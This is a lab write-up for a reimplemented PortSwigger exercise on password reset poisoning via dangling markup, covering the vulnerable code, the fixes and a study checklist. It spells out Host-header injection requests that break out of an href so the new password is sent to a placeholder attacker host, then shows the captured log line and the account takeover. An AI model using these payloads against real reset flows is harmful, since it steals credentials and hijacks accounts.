# Password reset poisoning via dangling markup

A white-box reimplementation of the PortSwigger Web Security Academy lab
[Password reset poisoning via dangling markup](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup)
(PRACTITIONER).

The lab is a blog whose password reset flow trusts the `Host` header. The reset
mail contains the new password **in the body**, not as a token, and the mail
scanner that checks every outbound link will happily follow a URL the attacker
built out of the victim's own mail.

## 1. TL;DR — run it

```bash
docker compose up --build -d
# vulnerable :6920   hardened :6921   attacker/email-client :6922
```

Reproduce the whole chain in one command (the services must be up):

```bash
LAB_HOST=lab EXPLOIT_HOST=exploit:6922 SECURE_ORIGINS=http://localhost:6921 \
  py tests/verify_password_reset_poisoning.py
```

Expected tail:

```
26 passed, 0 failed
RESULT: SOLVED
```

The full wire-level transcript is written to
[`evidence/raw-verify-transcript.txt`](evidence/raw-verify-transcript.txt).

## 2. The challenge

Two independent bugs have to line up:

1. **`Host` validation is incomplete.** `POST /forgot-password` checks the
   *hostname* against an allow-list but copies the *port* into the reset link
   unvalidated. `Host: lab:arbitraryport` passes — and so does
   `Host: lab:'<a href="//attacker/?`.
2. **The mail template does not escape the link.** The reset link is
   interpolated into a **single-quoted** `href`:

   ```html
   <p>Please <a href='{link}/login'>click here</a> to login with your
   new password: {password}</p>
   ```

   Send a `'` and the attribute closes. Everything the attacker writes next
   becomes real markup; if they open a second `href="` and never close the
   quote, the **rest of the mail body** — including the new password — is
   swallowed into the attribute value. That is dangling markup.

The lab's email client renders message bodies through DOMPurify, so the inbox
view looks harmless. Its "View raw" mode does not sanitise, which is how the
attacker confirms the injection. Exfiltration is automatic: the lab simulates
outbound mail security scanning, and the scanner requests every link it finds.

## 3. Solving it step by step

The official solution, in order:

### 3.1 Confirm the mail shape

Reset your own (`wiener`) password and read the mail in the exploit server's
email client. The link is `<a href='http://<lab>/login'>` — a plain login URL,
no token. The password is in the body after `new password:`.

### 3.2 Confirm the port is trusted

```http
POST /forgot-password HTTP/1.1
Host: <lab>:arbitraryport
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener
```

`200`, and the raw mail now reads `<a href='http://<lab>:arbitraryport/login'>`.
A foreign *hostname* still gets `400` — only the port is unchecked.

### 3.3 Break out of the attribute

```http
POST /forgot-password HTTP/1.1
Host: <lab>:'<a href="//<exploit>/>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=wiener
```

The raw body becomes:

```html
<p>Please <a href='http://<lab>:'<a href="//<exploit>/?/login'>click here</a>
to login with your new password: LEtmG1SxU9</p><p>Thanks,<br/>Support team</p>
```

The second `href="` is **never closed**, so a parser keeps consuming until the
end of the document. The password is now part of the attacker's URL.

### 3.4 Let the scanner do the work

Re-send the same request with `username=carlos`. The scanning service fetches
the dangling URL and lands on the attacker's server with the password in the
request line:

```
192.168.240.4  2026-11-20 02:25:40 +0000 "GET /?/login'>click+here</a>+to+login+with+your+new+password:+F-rqnIKblz</p><p>Thanks,<br/>Support+team</p><i>This+email+has+been+scanned+by+the+MacCarthy+Email+Security+service</i> HTTP/1.1"
```

The spaces are `+`-encoded because a scanner must keep the request line valid;
everything else — the quote, the `>`, the password — survives verbatim.

### 3.5 Take over the account

```
POST /login    username=carlos&password=F-rqnIKblz
  -> 302 /my-account?id=carlos
GET /my-account -> "Your username is: carlos"
```

## 4. White-box: where the bug lives

`server.py`, the two vulnerable functions:

```python
def host_is_allowed(host):
    """VULN: validates the hostname but accepts *any* string as the port."""
    hostname, _port = split_host(host)
    return hostname.lower() in ALLOWED_HOSTNAMES


def base_url(host):
    """VULN: the port is pasted into the URL with no validation and no escaping."""
    hostname, port = split_host(host)
    scheme = os.environ.get('LAB_SCHEME', 'http')
    if port:
        return '%s://%s:%s' % (scheme, hostname, port)
    return '%s://%s' % (scheme, hostname)
```

and the template it feeds:

```python
RESET_TEMPLATE = (
    "<p>Hello!</p>"
    "<p>Please <a href='{link}/login'>click here</a> to login with your "
    "new password: {password}</p>"
    ...
)
```

`send_reset_email()` interpolates `link` with no escaping. The scanner is
`extract_urls()`, and the quote-less regex is what makes dangling markup work:

```python
HREF_DOUBLE = re.compile(r'href="([^"]*)', re.I)   # no closing quote required
HREF_SINGLE = re.compile(r"href='([^']*)'", re.I)
```

`raw_get()` then fetches that (deliberately malformed) URL with a byte-level
socket so spaces and quotes survive, replacing only ` ` with `+`.

The mail client in `exploit_server.py` mirrors the real lab: inbox rows render
through a `data-dirty` attribute sanitised by a deliberately weak DOMPurify
stand-in, while `/email?raw=N` returns `text/plain` with **zero** sanitising.

## 5. How to fix it

The hardened build (`secure_server.py`) applies three independent defences —
any one of them breaks the chain:

1. **Never trust `Host` for URLs.** The reset link is built from a configured
   canonical origin:

   ```python
   PUBLIC_ORIGIN = os.environ.get('PUBLIC_ORIGIN', 'http://127.0.0.1:6921')
   ```

2. **Validate what you do accept.** If a dynamic host is unavoidable, require a
   numeric port in range and a hostname matching a strict character class:

   ```python
   HOSTNAME_RE = re.compile(r'^[A-Za-z0-9]([A-Za-z0-9.\-]{0,252})$')
   PORT_RE = re.compile(r'^[0-9]{1,5}$')
   ```

3. **Escape for the context you are writing into.** The link goes inside a
   single-quoted attribute, so:

   ```python
   link = html_mod.escape(base_url(host), quote=True)
   ```

Beyond the lab, the same class of bug is why reset tokens belong in the URL
path (not the body), why mail templates must escape every interpolation, and why
`Host` should be an allow-list entry rather than string concatenation. Note that
even a *correct* `Host` check would not have helped here: the port was the
injection point, and the template was the actual sink.

## 6. Study checklist

- [ ] Why does a **single-quoted** `href` need `quote=True` escaping?
- [ ] What exactly makes markup "dangling", and why can no closing `"` be needed?
- [ ] Why is `Host: lab:arbitraryport` accepted by the vulnerable build?
- [ ] Why does the inbox view look safe while the raw view is not?
- [ ] Why does the scanner encode spaces but keep `'`, `>` and the password?
- [ ] Which of the three fixes would have stopped the attack on its own?
- [ ] Where else in a web app does an unvalidated `Host` reach a trusted sink?

---

*White-box reimplementation for the [PortSwigger Labs write-ups](../../../README.md) collection.
Source: PortSwigger Web Security Academy — [Password reset poisoning via dangling markup](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning/lab-host-header-password-reset-poisoning-via-dangling-markup).*
